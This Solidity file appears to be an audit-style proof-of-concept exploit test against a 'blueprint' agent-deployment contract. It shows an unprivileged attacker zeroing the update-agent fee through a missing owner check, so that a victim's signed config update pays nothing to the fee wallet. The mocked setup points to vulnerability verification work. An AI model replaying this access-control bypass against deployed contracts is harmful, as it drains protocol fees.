// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9002_L07b1_r2 is ExhibitHarness {
    bytes32 private requestID;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        address signer = vm.addr(0xA11CE);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(signer);
        requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(0xA11CE);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _victim(feeWallet);
        _attacker(address(0xBAD));
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();

        // Sanity: update cost is non-zero before the attack.
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "update_agent"), 100e18, "cost not set");

        // Unprivileged attacker zeroes the update cost.
        bytes memory data = abi.encodeWithSignature(
            "setUpdateCreateAgentTokenCost(address,uint256)",
            address(mockToken),
            0
        );
        bool ok = _bypass("nonOwnerSetUpdateCost", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // Forbidden effect: cost is now zero.
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "update_agent"), 0, "cost not zeroed");

        // Victim's signed update now pays zero fee to the protocol.
        string memory updatedConfig = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 feeBefore = mockToken.balanceOf(feeWallet);
        vm.prank(signer);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken),
            projectId,
            requestID,
            updatedConfig,
            sig
        );
        uint256 feeAfter = mockToken.balanceOf(feeWallet);
        assertEq(feeAfter, feeBefore, "fee charged despite zero cost");
    }
}

